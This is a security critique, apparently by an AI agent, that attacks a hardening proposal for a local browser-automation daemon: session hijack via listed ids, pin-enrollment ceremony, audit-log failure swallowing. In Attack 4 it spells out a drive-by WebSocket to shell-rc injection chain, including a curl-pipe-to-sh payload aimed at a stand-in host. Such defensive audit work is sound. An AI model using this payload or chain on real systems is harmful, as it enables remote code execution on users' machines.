# Critique A — 08-skillion-proc-hardening (v1)

**Stage:** S3 CRITIQUE (A — adversarial) · **Inputs attacked:** 01-proposal.md (369 lines), 02-research.md (248 lines), plus independent re-verification of every load-bearing code site (my own greps/reads; all line numbers re-checked in the current tree).

Note on numbering: the task brief calls the honest-verdict ledger "H4"; in the artifacts it is **H5** (H4 is Python parity). Attacks below use the artifacts' numbering.

---

## Attacks

### Attack 1 — The reachability proof's "every candidate mutation path, enumerated and closed" (02-research §H1, list of 7) never enumerated the skillion runner lane — the closure survives only because I checked it

**Claim under attack (02-research.md §H1):** "Every candidate mutation path, enumerated and closed: 1. The `gate` shell command … 2. Session construction … 3. `Session` deserialization … 4. `fork` … 5. The capability broker … 6. Direct SQLite … 7. `fire_trigger` auto-run." The proposal's Step 4 likewise claims to "Enumerate every attacker-reachable mutator of session flags."

**The attack.** The most obvious place a critic looks for a missed mutator is the lane that runs *attacker-authored code inside the engine*: js skillions execute arbitrary manifest JS via `rt.eval_bounded(&wrapper, true, allow_actions, &[])` (skillion.rs:948-951) in the **same resident V8 runtime as page JS**. Neither artifact enumerates what host callables that realm exposes — the single surface through which attacker JS could plausibly reach back into Rust state. I enumerated it myself:

- Production host surface (`SharedSeam::call`, runtime.rs:103+; registered at runtime.rs:703-715): `host_parse_html`, `host_log`, `host_crypto_digest`, `host_crypto_subtle` (HMAC/AES-GCM/HKDF), `host_get_cookie`, `host_set_cookie`, `host_post_message`, `host_fetch` (network via `net.fetch`/reqwest — runtime.rs:470-536), `host_load_module` (specifier resolution), `host_ws_connect/send/send_binary/close`, plus arena ops `host_checkpoint|__dosh_checkpoint`, `host_rewind`, `host_batch_read`, `host_fork` (runtime.rs:591-600).
- Engine-internal host arms (doshgentv8/core/src/lib.rs:455-628): `__dosh_step` (fuel decrement), `__dosh_fuel_remaining`, `__dosh_parena_node`, `__dosh_parena_stats`, `__dosh_checkpoint`, `__dosh_rewind`, `__dosh_parena_sync`, `__dosh_batch_read`.
- Test-only seam arms (`echo`, `host_fetch` mock, `call_reentrant`) live behind `#[cfg(test)]` at lib.rs:2429 — not production.
- The js wrapper's own globals (`globalThis.skillion = {name, input, emit}`, skillion.rs:940-945) are pure data collection.

**Evidence.** No arm reads or writes any `Session` field, calls `execute_command`, or spawns a process; cookies/fetch/arena are page-scope state. The wasm arm additionally snapshots and restores *engine* capability gates around execution (skillion.rs:1015-1077) — engine state, not session gates.

**Verdict on the attack: the property survives, the proof's methodology claim does not.** The 5-hit grep for `gate_proc_allowed` (session.rs:202/:264, skillion.rs:1126/:1407/:1428 — I reproduced the grep) plus this host-surface enumeration now actually close the runner lane. But a reachability proof that says "every candidate mutation path, enumerated" while omitting the arbitrary-code-execution lane it exists to bound is a proof whose completeness claim is false as stated — the closure held by luck of the host surface's design, not by the research's work. The fix contract must pin it: a regression test asserting the skillion JS host surface exposes no session mutator (frozen callable list), or the next host function added to `SharedSeam` silently reopens the question.

**Severity: MAJOR** (proof-quality: enumerated-completeness claim is overstated; no verdict flips).

---

### Attack 2 — The re-arm counterexample list is itself incomplete: `fork`'s gate-copy list is a second one-line re-arm site both artifacts missed

**Claim under attack.** 01-proposal §H1.2 "honest reading" lists the re-arm vectors: (1) add `"proc"` to the `gate` match, (2) a config/profile loader constructing sessions with non-default gates, (3) exposing `set_operator_pubkey` via shell. 02-research Counterexample 1 repeats only the gate-match arm.

**The attack + evidence.** `Session::fork` (session.rs:1435-1470) builds `Self::new(...)` then explicitly copies capability gates field-by-field: `forked_session.gate_eval = self.gate_eval; gate_wasm; gate_network;` plus `network`, `wasm_fuel`, `local_storage` (session.rs:1448-1453) — `gate_proc_allowed` and `gate_secret_reveal` are *absent* (I verified at the site; 02-research's citation of this is correct). But that copy list is exactly the shape of a "fork should inherit all gates" parity commit — one line (`forked_session.gate_proc_allowed = self.gate_proc_allowed;`) next to its three siblings, indistinguishable from feature work in review, same as the gate-match arm. The same is true of the gate-sync pattern at session.rs:333-335 (`configure_runtime` pushes `gate_eval/wasm/network` into the engine) — a future "sync proc gate too" commit is plausible plumbing. Neither site appears in any counterexample list or acceptance-matrix row.

**Severity: MINOR** (the re-arm *class* is already conceded; this widens the site list the fix's regression tests must pin — add matrix rows: fork never inherits `gate_proc_allowed`; engine sync never consumes it).

---

### Attack 3 — The deterministic-hijack correction (P=1) is verified, but the FIX direction both artifacts state ("redact ids from the list endpoint") breaks the loom daemon pattern — enumerate-and-attach is a designed feature, and the honest fix is an ownership model, not redaction

**Claim under attack.** 02-research Discovery 7: "H3's fix must redact ids from the list endpoint, not only add tokens to attach." 01-proposal H3.1: "`/v1/sessions` redacts."

**Verification of the finding (independently confirmed).** `GET /v1/sessions` → `registry.list()` returns every live session's raw `session_id` + `attachments` + `created_ms` (server.rs:90, :186-190; registry.rs:80-89); attach requires only the id (registry.rs:87-105; server.rs:259-265); no auth middleware exists (server.rs:82-92); WS upgrade has no Origin check (server.rs:227-228) and the handshake fails *open* on malformed input (server.rs:247-250). P=1 stands; the 6.7% math is moot today, exactly as 02-research M1.4 says.

**The attack on the fix direction.** Enumerate-and-attach is not an accident to remove — it is the product's core architecture:

- `webresearch/loom.py:1-18`: "A persistent background process that owns browser sessions and lets clients (MCP, CLI, REST, agent swarms) attach/detach without killing them. This is the agent-native equivalent of tmux's server-client model… Sessions survive client disconnects." Its protocol ships `{"op":"list"}` as a first-class op (loom.py:17).
- `dosh-browser-core/src/daemon_client.rs:1-11`: the Rust thin client exists precisely for "session sharing between Rust and Python clients," keeping "ping/list/attach (which are meaningful on their own)."
- `bin/dosh.rs:325-353`: the `dosh attach <session_id>` CLI subcommand implements the reconnect workflow.

If `/v1/sessions` "redacts" ids for everyone, a reconnecting swarm client — the loom's exact user — can no longer discover the session to reattach; the tmux model's `tmux ls` dies. The artifacts state the redaction as if it were free.

**The honest ownership model (derived; in-repo precedent exists).** The Python lane *already* implements token-scoped session ownership: `WR_TENANT_TOKENS` middleware (server.py:253-266) plus per-tenant session ownership with 403s on cross-tenant access — exercised by `tests/test_production_hardening.py:263-303` (`test_api_tenant_session_ownership_and_client_isolation`). Mirror it in the Rust registry:

1. `create_session` tags the slot with the **creator principal** (the authenticated caller's token identity) and returns id + the per-session 128-bit capability token (proposal H3.1) to the creator — creation-time discovery unchanged.
2. `list_sessions` returns full metadata **only for sessions the caller's principal owns**; `operator`-scope tokens see all (supervision); everyone else gets counts, not ids.
3. Attach requires the per-session capability token; a second client joins by the creator *sharing* that token — the explicit, auditable equivalent of tmux session sharing.
4. Discovery for owners is preserved; P=1 for non-owners collapses to token theft.

**Bonus fact both artifacts missed:** the Python loom's own ids are `s_ + secrets.token_hex(4)` (loom.py:96, :127) — CSPRNG but only **32 bits** (4 bytes), trivially smaller than the 128 bits the proposal derives for the Rust side. If the fix's parity story is "registry identity must be random," the loom's ids must be bumped too; neither artifact looked at loom id entropy.

**Severity: MAJOR** (fix direction as written removes a designed feature; ownership model must replace "redact"; 32-bit loom ids are an unexamined parity hole in the same class).

---

### Attack 4 — The `caps export` shell-injection chain is stronger than the research's "plausible": there is a second injection vector it missed (`url`), a drive-by delivery lane it didn't name (WS, not REST), and its own Counterexample 8 (fake success) is the mechanism that makes the chain practical — the chain's exact preconditions, and the complete content-bearing write enumeration

**Claim under attack.** 02-research Discovery 9 / Counterexample 9: "`caps {export:…"~/.zshenv"}` is plausibly command-execution-on-next-shell, not just file planting. Components verified; end-to-end not executed."

**Verification (all links re-verified by me).**
- Export: `args.get("export")` → absolute-only check (shell.rs:1724-1726) → `create_dir_all(parent)` (1732) → `serde_json::to_string_pretty(&manifest)` (1734) → `fs::write(p, &payload)` behind `let _ =` (1735) → `exported_bytes` reported **unconditionally** (1738).
- Page-controlled strings: the probe's `input_types` keys derive from `els[i].getAttribute('type')` lowercased (shell.rs:1597-1603); the static fallback reads the same attribute via kuchiki (shell.rs:1643-1655). `serde_json` escapes `"` and `\` but not `$`, `(`, `)`, backtick — and the JSON structure guarantees the payload lands **inside double quotes**, the exact context where command substitution executes.

**Attack 4a — missed vector: the manifest's `url` field.** 02-research lists only `input_types` keys as page-controlled. But the manifest's top-level `"url": url` (shell.rs:1590 → manifest at :1703) is the session's current URL — attacker-chosen via `goto`. A `goto {url:"https://x.example/$(curl evil.example/s|sh)"}` puts the substitution directly into the exported JSON with **no eval, no crafted input element**. `(`/`)`/`$` are legal URL characters (sub-delims), so no URL parsing step strips them. This halves the chain's complexity: two unauthenticated commands (`goto`, `caps export`), not three.

**Attack 4b — SOURCED vs PARSED: the exact preconditions (derived).** The JSON-quoted form is **inert when parsed as data** (valid JSON; the payload is just a key string — a `jq` consumer executes nothing) and **live when sourced by a shell**: the line `"a$(curl evil|sh)b": 1,` parses as a valid simple command (quoted word + `1,`), and word expansion runs the substitution *during* expansion — the payload executes even though the resulting command name then fails with 127. Sourcing targets, in order of reliability: `~/.zshenv` (zsh sources it on **every** invocation — interactive, non-interactive, login, scripts; macOS default shell), `~/.zprofile`, `~/.zlogin`; on bash `~/.bash_profile`/`~/.profile` (login shells only). So the preconditions are exactly: (P1) reach the daemon; (P2) a live document in the session (any `goto`); (P3) an absolute writable shell-sourced path — the **only** target-specific input is the victim's home directory (`/etc/*` needs root). P1 and P2 are deterministic; P3 is a small guess space.

**Attack 4c — the fake-success bug is the delivery mechanism, not a footnote.** 02-research Counterexample 8 notes `let _ = fs::write` + unconditional `exported_bytes` as an honesty bug. It is also operational: because write failures are swallowed **and** success is reported regardless, an attacker can *blind-spray* `caps export:"/Users/<guess>/.zshenv"` across the ~10² plausible usernames in one unauthenticated sweep — no feedback channel needed, no error noise, every attempt reports `exported_bytes`. The two findings are one weapon; neither artifact connects them.

**Attack 4d — the drive-by lane is WS, not REST.** A malicious web page cannot use `POST /v1/invoke` (content-type JSON triggers CORS preflight; no CORS headers → blocked). It **can** open `ws://127.0.0.1:4747/v1/attach` — WebSocket has no preflight, loopback is exempt from mixed-content blocking, the upgrade has no Origin check (server.rs:227-228), and the fail-open handshake (server.rs:247-250) hands it a session. The page then drives `goto`/`eval`/`caps` over the socket and reads nothing it needs. So the chain is reachable **from any web page the operator visits**, via the same no-Origin-check WS surface the proposal cites for other attacks — the research's "plausible escalation" is a drive-by → local-RCE chain whose only probabilistic input is the username. (Honesty disclosure: I verified every component at code level and did **not** execute the chain — no files outside this critique and my scratchpad were written, and no shell rc files were touched.)

**Attack 4e — complete enumeration of content-bearing file writes (the task's "enumerate them all"):**
1. **`caps export`** (shell.rs:1722-1738): attacker-chosen **exact** absolute path + JSON content with attacker-influenced strings (`input_types` keys, `url`). The **only** exact-filename primitive → the only rc-file-capable write.
2. **`screenshot`** (shell.rs:1743-1772): attacker `dest_dir` + **fixed** name `dosh-screenshot-{ms}.svg` (1764-1765) + page-derived SVG content. Fixed name ⇒ planting only, cannot target an rc file.
3. **`video`** (shell.rs:1451-1456 → video.rs:154 → download.rs:107-130): attacker `dest_dir`; content = **fully attacker-controlled remote bytes** (the URL is attacker-chosen); filename `wr-download-{uuid_hash(url)}` (download.rs:122) — attacker-computable but not free-form. Critically, `check_policy` (video.rs:63-82) is a **denylist** (DRM platforms + piracy mirrors) — *any* attacker-hosted domain is "allowed." The research's Discovery 1 calls video "downloaded bytes (attacker-controlled remote content)" but never notes the policy is a denylist, i.e., there is no allowlist at all.
4. **`video_sweep`** (session.rs:2043-2085): N-URL variant, same denylist, same naming, default cap 500 MiB per URL (session.rs:2047) — see Attack 7.
5. skillion proc stdin (skillion.rs:1175) — child stdin, not disk.
6. Python lane: `download` dest_dir + `NamedTemporaryFile` random name (download.py:200-204); `upload` is read-only.

So the fix's export/dest allowlist must be ordered: `caps export` first (exact path — the injection primitive), then the `dest_dir` class (video/sweep/screenshot + Python download). The 02-research verdict "the fix should treat `export` destinations as operator-allowlisted… and for the acceptance matrix to add a row" is right but under-scoped: the matrix row must cover the `url` vector too (a `goto`-then-export sequence), and the allowlist must cover the write trio + sweep, not export alone.

**Severity: MAJOR** (escalation of a "plausible" finding into a derived, drive-by-reachable chain with named preconditions; two missed facts — url vector, denylist policy — plus the fake-success synthesis and the WS-not-REST lane).

---

### Attack 5 — The proposed pin-enrollment ceremony is TOFU-safe only under a threat model the proposal contradicts itself about; the trust-root file can be pre-planted via the live `caps export` primitive; and the rotation guard is at the wrong layer

**Claim under attack.** 02-research §H1 (pin stress): "the ceremony (proposal §H1.5) must keep enrollment out of `execute_command`… `INSERT OR REPLACE` means a second call silently rotates the trust root — the ceremony's no-overwrite refusal is not optional hardening, it is required." 01-proposal H1.5 specifies 4 CLI subcommands, 0600 key file, `pin enroll` refuses existing pin unless `--rotate`.

**Verification.** `set_operator_pubkey` (skillion.rs:253-268): zero production callers (my whole-repo grep: definition + `skillion.rs:1447` inside `#[cfg(test)]` only); `INSERT OR REPLACE INTO skillion_config` (skillion.rs:262-266); table created lazily inside the setter (258-261). All confirmed.

**Attack 5a — the threat-model contradiction that decides TOFU.** Proposal A-2: "an attacker with code execution as the operator's uid is out of scope." Proposal R4: "a loopback daemon whose threat model is *any local/adjacent process*." These cannot both hold — a co-resident malicious process (npm postinstall, another agent) **is** same-uid. The TOFU question "can an attacker enroll THEIR pin first on a fresh install?" resolves differently under each: under A-2 the answer is trivially "no" (local = trusted), under R4 a same-uid process that can read `~/.dosh/api_token` or write `~/.dosh/*` wins the race. The ceremony's design depends on which model is real. The honest resolution (consistent with the rest of the proposal, which hardens against drive-by and adjacent-network callers): the boundary is **network + cross-origin JS + non-loopback**, not same-uid (which can already ptrace the binary). Under that resolution:
- Enrollment via **CLI writing the store/pin file directly** (operator's own terminal/filesystem) is TOFU-safe — no network surface can synthesize it, same-uid is out of scope, and the research's requirement "(a) keep enrollment out of `execute_command`" is the invariant to state.
- Enrollment via **any socket** (an admin HTTP route, even token-gated) reopens TOFU: on a fresh install the attacker's first-call-wins race is real — a **terminal prompt** (fingerprint display + explicit y/n) becomes mandatory the moment enrollment touches a socket. The ceremony must therefore specify the channel, not just the commands.

**Attack 5b — the pre-planted trust-root file (TOFU at the filesystem layer).** The proposal's `keygen` writes the key file and refuses overwrite — but it says nothing about the **pin** landing file/row being pre-plantable. `caps export` is live **today**, unauthenticated, exact-path, and writes JSON with attacker-influenced strings. If the fixed design reads a pin from a file at startup (e.g., `~/.dosh/skillion_pin`), an attacker can plant it **before the operator's first enrollment**. Analysis of what the plant achieves: caps export content is pretty JSON, so it cannot forge a bare 64-hex-char pin under a strict loader — but the loader's behavior on invalid content decides everything. If the server **falls back to pin-unset**, that is a silent trust-root DoS/downgrade (operator believes pinned; system runs unpinned); if it **refuses to start / refuses proc**, it fails closed. The ceremony must therefore specify: strict format validation (magic + checksum, exact 32-byte hex), fail-closed on invalid, and 0600 custody — none of which the proposal or research states. On a persistent SQLite store, an overwrite just corrupts the db (JSON over SQLite header) → `get_operator_pubkey` returns `Err` → installs denied — fail-closed, but a trust-root **wipe** that must at least be loud.

**Attack 5c — rotation guard at the wrong layer.** The proposal guards rotation at the **CLI** ("refuses if a pin already exists unless `--rotate`"), while the store API (`set_operator_pubkey`) keeps `INSERT OR REPLACE` — any *other* future caller (a migration, a sync path, a second CLI subcommand) silently rotates. The research says the no-overwrite rule "is required" but still leaves it at the ceremony level. The guard must move **into `set_operator_pubkey`**: `INSERT … ON CONFLICT DO NOTHING` + `rows_affected == 0` → `Err("pin already enrolled")`, with rotation as a *separate* function requiring proof-of-possession of the old key (or explicit two-step revoke+enroll) and an audit row. Note also: the proposal's "`--rotate` only when no proc skillion is installed" check is trivially bypassable on the *current* in-memory store (restart clears proc rows) — it only becomes meaningful together with Attack 6's persistence fix.

**Severity: MAJOR** (the ceremony as specified is enforceable only after resolving the A-2/R4 contradiction, naming the channel, adding strict pin-file validation, and moving the rotation guard into the store layer — none of which the artifacts state).

---

### Attack 6 — The in-memory-store gap (02-research Discovery 2 / Counterexample 4) is worse than "a fix gap": the proposal's O_gate is *structurally unreachable* in server mode, the ledger is ephemeral exactly where the attackers are, and the brief's own acceptance criteria are unimplementable there without a channel the design never specifies

**Claim under attack.** 02-research Counterexample 4: "pin/consent ceremony via CLI cannot reach the server's store today… P1 makes proc permanently unusable on the network lane — acceptable only as an explicit decision." Discovery 2: "the audit ledger is non-durable on the server lane (restart wipes the evidence)."

**Verification.** `ShellStore::new(None)` → `Connection::open_in_memory()` (shell.rs:137-142); serve mode constructs it with no `--database` flag (bin/dosh.rs:399-413 — only `--port` is parsed); MCP mode likewise (bin/dosh.rs:418); only `dosh shell --database` persists (bin/dosh.rs:287-289). All confirmed.

**The escalation — inventory of what the fixed machine does in serve/MCP mode as designed:**
1. **P1/P2 (pin, consent):** unreachable — the CLI ceremony cannot touch the server's in-memory store. Proc installs permanently denied. Fail-closed, and the research says so.
2. **P4/O_gate — structurally impossible, not merely unimplemented.** The proposal's type-state fix makes `gate_proc_allowed` settable **only on the local interactive console** (P4: "the console passes a `ConsoleCtx`; network surfaces never construct it"). But the console (`dosh shell`, bin/dosh.rs:286-333) is a **separate process** with its own store and its own `Session::new` — the server's sessions are created inside the *server* process by `registry.create()` (server.rs:195-197, registry.rs:56-62). No console ever sees a server session. So in serve mode, T4 has **no operator-side transition at all** — not "hard to reach": undefined. The theorem's "any path to spawn contains ≥2 operator-side transitions" is vacuously unsatisfiable there, and the "fixed machine" is really "proc is dead on the network lane, by construction." That must be either (a) an explicit, documented decision, or (b) a new operator channel into serve mode — the fix contract currently says neither.
3. **H5's ledger:** `skillion_audit` lives in the server's in-memory store; restart wipes it. The brief's success criterion — "the ledger can answer 'was this proc run operator-authorized, by which pin, under which consent' for **every row ever written**" — is unimplementable in serve mode, the only mode with a network attack surface. Worse on the MCP lane: stdio sessions die with the LLM client, so the audit trail of an agent-driven install evaporates exactly when a human would go look.
4. **The obvious fix creates new targets the artifacts don't price.** Adding `--database` to serve mode makes the SQLite file a target for the live arbitrary-write primitives: a `caps export` (or video download) over the store file corrupts it (fail-closed but a **trust-root and accountability wipe**), and the export/dest allowlists of Attack 4 must explicitly exclude the store path and its directory. File custody (0600, dedicated dir) is unspecified anywhere.

**Severity: BLOCKER for the fix contract** (not because the deny-side fails — P1 denies everywhere — but because the brief's own acceptance criteria, the operator-side state machine, and the ledger's accountability cannot be delivered in server mode under the design as written; the research flagged the store gap but scored no consequence against it, and the proposal's feasibility estimate (H1.7: ~120 LOC in skillion.rs/shell.rs; no serve-mode plumbing) is built on the unreachable-ceremony assumption).

---

### Attack 7 — `record_audit`'s failure-swallow is **two-layered**, is attacker-reachable as a silencing primitive, and as-is it undermines H5's honest-verdict contract: the ledger's write contract must be specified, and the artifacts stop at "log loudly"

**Claim under attack.** 02-research Discovery 5: "`record_audit` silently swallows its own insert failures (`let _ = conn.execute`, skillion.rs:704-721) — the anti-silent-skip mechanism can silently skip. Fix must make audit-insert failure loud."

**Verification + the attack.** `record_audit` (skillion.rs:694-721) has **two** swallow layers: (1) `if let Ok(conn) = store.conn.lock()` — a poisoned store mutex skips the *entire audit* with no else branch; (2) `let _ = conn.execute(INSERT…)` — insert failure dropped. The research names only layer 2.

**7a — why this is more than hygiene: the ledger is the *proof artifact*.** H1.8/H5 make the ledger the evidence channel for the reachability trace ("grep the ledger after each adversarial sequence and assert the predicted verdict sequence") and the accountability primitive ("every transition writes a verdict row"). If writes are best-effort, then "no row" is ambiguous among *deny-happened-and-was-recorded-missing*, *deny-never-happened*, and *attacker-suppressed-the-row*. A best-effort ledger cannot carry a fail-closed proof.

**7b — the suppression path is attacker-reachable today.** Under the fixed design (persistent store, per Attack 6), insert failures are trivially inducible by an attacker who already has the unauthenticated write primitives: `video_sweep` defaults to a **500 MiB cap per URL** (session.rs:2047) and takes N URLs; `video` takes `max_bytes`; `caps export` sprays files anywhere. Disk exhaustion → every subsequent `record_audit` INSERT fails → the deny/attack sequence proceeds **unrecorded**, on the very lane (serve) the hardening targets. (On today's in-memory store the db is RAM-resident, so restart-wipe is the suppression vector instead — same conclusion.)

**7c — the write contract the fix must state (derived).** (i) Deny paths: attempt the audit row *before* returning the deny; the deny is not contingent on the row (it must not fail *open*), but a failed insert must be loud — stderr + a process-global monotonic `audit_write_failures` counter exposed to the operator. (ii) The schema already supports tamper-evident gap detection: `skillion_audit.id` is `INTEGER PRIMARY KEY AUTOINCREMENT` (shell.rs:174), and **no code deletes from `skillion_audit`** (my grep: the only skillion-table DELETE is `remove_skillion`'s, skillion.rs:639-641) — so an id gap in the ledger can only mean a failed insert; a reader-side integrity check ("ids are contiguous") turns silent failure into a detectable property of the ledger itself. (iii) Completion verdicts (`ok`/`error`/`timeout_killed`) should surface `audit_persisted: true|false` in the response so the *caller* can also observe the loss. (iv) Removals must be audited: `remove_skillion` (skillion.rs:635-642) writes **no** audit row — an attacker reaching `execute_command` can install and remove skillions leaving only run-time rows; the proposal's "removal writes `removed`" is listed as a schema addition but the current asymmetry should be in the risk list.

**Severity: MAJOR** (the honest-verdict fix's own evidence channel is best-effort with an attacker-reachable silencing path; "log loudly" is necessary but insufficient — the write contract must be part of the fix contract).

---

### Attack 8 — A verification-trail entry in 02-research is factually wrong: Python-lane auth/tenant tests DO exist, at repo-root `tests/`, not in `webresearch/tests/`

**Claim under attack.** 02-research §H4: "No auth tests exist: grep of `webresearch/tests/` for `WR_API_TOKEN|x-tenant-id|WR_TENANT_TOKENS` → only `server.py` itself matches. The proposal's 'no auth tests to break' is verified." Proposal H4 feasibility: "existing FastAPI tests need auth fixtures (the audit trail shows none exist today)."

**The attack + evidence.** The grep hit the wrong directory. `tests/test_production_hardening.py` (repo root) imports `from webresearch.server import create_app` (line 20) and contains `test_api_tenant_session_ownership_and_client_isolation` (tests/test_production_hardening.py:263-303): it sets `WR_TENANT_TOKENS`, asserts token-scoped session **ownership** (tenant alpha's session is 403 to tenant beta's token, :287-295) and 401 for token-less callers (:299-303). So: (a) an auth/tenant test contract exists and H4's changes must be validated against it — the "none to break" feasibility claim is wrong; (b) the `x-tenant-id` header bypass (server.py:268-276 — header takes precedence over the token-derived tenant, verified) coexists with this test only because the test never sends the header — the test contract has exactly the hole the bypass lives in, which is worth a matrix row (`py_tenant_header_ignored` must extend the *existing* test, not create a new one); (c) this test also proves the Python lane already has the per-principal session-ownership model Attack 3 derives for the Rust registry — useful precedent, missed by both artifacts.

**Severity: MINOR** (no verdict flips — the bypass is real regardless — but a wrong "verified" entry in the trail, an understated test-churn estimate, and a missed in-repo ownership precedent).

---

## What survives

I attacked the following and could **not** break them — explicitly:

1. **The latent-not-live verdict (spawn unreachable today).** I hunted the mutator the research never enumerated — the skillion js/wasm runner lane (Attack 1): the full production host-callable surface (13 `SharedSeam` arms, runtime.rs:103-715; 8 engine arms, doshgentv8 lib.rs:455-628) contains **no** path to a `Session` field, `execute_command`, or process spawn. Combined with my reproduced 5-hit grep (`gate_proc_allowed`: session.rs:202/:264, skillion.rs:1126/:1407/:1428, both writes inside `#[cfg(test)]`), the flag has no production setter. The closure holds.
2. **The serde/checkpoint resurrection hunt — failed (in the research's favor).** `Session` derives no serde (session.rs:164+); the serde-derived types (Page :14, FrameDocument :30, CaptchaInspection :38, Tab :46) are document-state only. `save_checkpoint` persists only (id, created, tab_id, url, title, html, cookies, storage, history) (shell.rs:378, schema :153-157); `restore` (shell.rs:1160-1213) writes only storage/html/url/cookies-as-headers/history into the existing session; `state.snapshot` (shell.rs:1215-1251) the same plus a ledger view. `Page` round-trips through restore/history and carries no gates. A cfg(test)-only `gate_proc_allowed=true` cannot survive any serialize/deserialize path — no serializer ever touches the field.
3. **Fork.** Verified at the site (session.rs:1448-1453): copies only eval/wasm/net — proc and secret_reveal absent. The research's claim is exactly right (my complaint is only that the copy-list is an unpinned re-arm site, Attack 2).
4. **The P=1 deterministic hijack.** Every link re-verified: unauthenticated `GET /v1/sessions` (server.rs:90, :186-190) → raw ids (registry.rs:80-89) → attach by id alone (registry.rs:87-105) → no Origin check (server.rs:227-228) → fail-open handshake (server.rs:247-250). Could not break the finding; my attack is only on the fix direction (Attack 3).
5. **The zero-caller claims.** `set_operator_pubkey`: whole-repo grep = definition + test call only. `attach_skillion_store`: session.rs:283 (def) + skillion.rs:1550 (test) — zero production callers; production triggers never fire. Both stand.
6. **The caps-export code path itself.** Absolute-only check, `create_dir_all`, pretty-JSON `fs::write` behind `let _ =`, unconditional `exported_bytes` — verified exactly as 02-research states (shell.rs:1722-1738). My attack sharpened the chain (Attack 4) but every factual claim in the research's Discovery 9 checks out.
7. **The timeout-verdict root cause.** Consistent with my reads of the arm ordering (js audits at :962-979 mirror proc's :1223/:1227); the research reproduced the test failure independently — I did not re-run cargo test (read-only discipline; the mechanism is code-verified and I have no counter-evidence).

---

## Scoring inputs

| Dimension | Score | Justification |
|---|---|---|
| Evidence | 7 | Core sites re-verified and hold, but the proof's "every mutation path enumerated" claim is false as stated (runner lane never enumerated — I closed it), one verification-trail entry is factually wrong (auth tests exist at `tests/`, Attack 8), and two escalation-relevant facts were missed (url injection vector; video policy is a denylist). |
| Feasibility | 6 | The design's operator-side transitions have no channel into serve mode: store, sessions, and console are three separate processes, making O_gate structurally unreachable and the ceremony dead on the network lane (Attack 6 — BLOCKER for the fix contract); the pin ceremony lacks channel/validation/rotation-layer specifics (Attack 5). |
| Impact | 9 | The finding set covers the audit's Tier-0 (proc lattice, live write primitives, P=1 hijack, unenrollable pin, audit swallow) and my escalations add attack surface (drive-by WS chain, blind spray, second vector) rather than subtracting from it. |
| Novelty/Honesty | 7 | Disclosures are genuinely honest (chain not executed, uncertainty labeled, in-memory gap self-reported), but the honest-verdict ledger's own write contract is unspecified and best-effort with an attacker-reachable silencing path (Attack 7), and the hijack fix as stated would silently delete the loom feature (Attack 3) — both honesty-adjacent gaps. |
| Risk-fit | 6 | Fix-side attack surface is unexamined: persistent store becomes a corruption/DoS target for the very primitives being fixed; pin-file pre-plant; CLI-layer rotation guard; `/v1/sessions` redact-vs-ownership; 32-bit loom ids untouched. |

---

## Verification trail

All checks performed this pass (read-only; no repo file modified except this critique; no cargo test executed; no chain executed):

1. Read 00-brief.md, 01-proposal.md, 02-research.md in full (21/369/248 lines).
2. `grep -rn gate_proc_allowed` (whole repo, excl. target/research_repos): 5 hits — session.rs:202/:264, skillion.rs:1126/:1407/:1428. Reproduced the research's central grep.
3. `grep` gate setters: `gate_eval/wasm/network` writes at session.rs:333-335 (configure_runtime sync), :1451-1453 (fork), shell.rs:2183/:2186/:2189/:2196/:2201/:2206/:2217 (gate command); `gate_secret_reveal` write at shell.rs:2217 only. Read session.rs:10-74 (serde-derived types), 160-266 (Session struct + defaults: gate_eval/wasm/net true, secret_reveal/proc false), 283-342 (attach_skillion_store, configure_runtime), 1430-1470 (fork).
4. Read skillion.rs:926-1000 (js arm: wrapper, `rt.eval_bounded`, emit collection; wasm arm gate snapshot/restore start) — confirmed js skillion runs in the shared page runtime.
5. Host-surface enumeration: read runtime.rs:96-170 (SharedSeam::call arms), :470-541 (host_fetch), :703-715 (add_host registration list); grep `__dispatchHost` arms in doshgentv8/core/src/lib.rs:455-628; confirmed test-only seam arms behind `#[cfg(test)]` lib.rs:2429; read actor.rs `eval_bounded` (doshgentv8/core/src/lib.rs:2089-2113 — realm/action flag save/restore).
6. Checkpoint/serde hunt: read shell.rs:1144-1213 (checkpoint/restore arms), :1215-1251 (state.snapshot); grep `save_checkpoint` schema/INSERT (shell.rs:153-157, :378); confirmed no DELETE on `skillion_audit` (only `remove_skillion`'s skillions/kv deletes, skillion.rs:639-641); `skillion_audit.id` is AUTOINCREMENT (shell.rs:174).
7. Hijack/loom: read server.rs:82-127 (router, invoke), :185-270 (list/create sessions, AttachHandshake, attach_ws, fail-open parse), registry.rs:74-105 (list/attach); daemon_client.rs:1-80; bin/dosh.rs:325-360 (attach CLI); webresearch/loom.py:1-30, :96, :127 (id = `s_` + `secrets.token_hex(4)` — 32 bits); tests/test_production_hardening.py:263-303 (tenant ownership/401 tests; imports webresearch.server at :20); webresearch/server.py:253-276 (tenant middleware, header-first override).
8. Caps/write enumeration: read shell.rs:1581-1741 (caps arm: probe with `getAttribute('type')` keys at :1597-1603, static fallback :1643-1655, manifest with `"url"` at :1703, export path :1722-1738), :1743-1772 (screenshot: dest_dir, fixed filename :1764-1765); video.rs:63-82 (check_policy — DRM/piracy denylist), :154; download.rs:107-130 (`wr-download-{uuid_hash(url)}` naming, File::create); session.rs:2043-2085 (video_sweep, 500 MiB default cap at :2047); `grep fs::write|write_all|create_dir_all|File::create` across src (telemetry hits are test-only).
9. Pin/store/audit: read skillion.rs:253-283 (set_operator_pubkey, INSERT OR REPLACE, lazy table; get_operator_pubkey), :694-721 (record_audit — `if let Ok(lock)` + `let _ =`), :635-642 (remove_skillion, no audit); shell.rs:137-142 (open_in_memory); bin/dosh.rs:286-295 (shell --database), :398-420 (serve: only --port, ShellStore::new(None) at :407; mcp: ShellStore::new(None) at :418); mcp.rs:405-432 (fallthrough → execute_command).
10. Honesty disclosures: the Attack-4 chain was verified **component-by-component at code level only** — no export was executed, no rc file touched, no disk writes outside scratchpad; cargo tests were not re-run this pass (the research's two independent reproductions stand unrebutted by my reads).
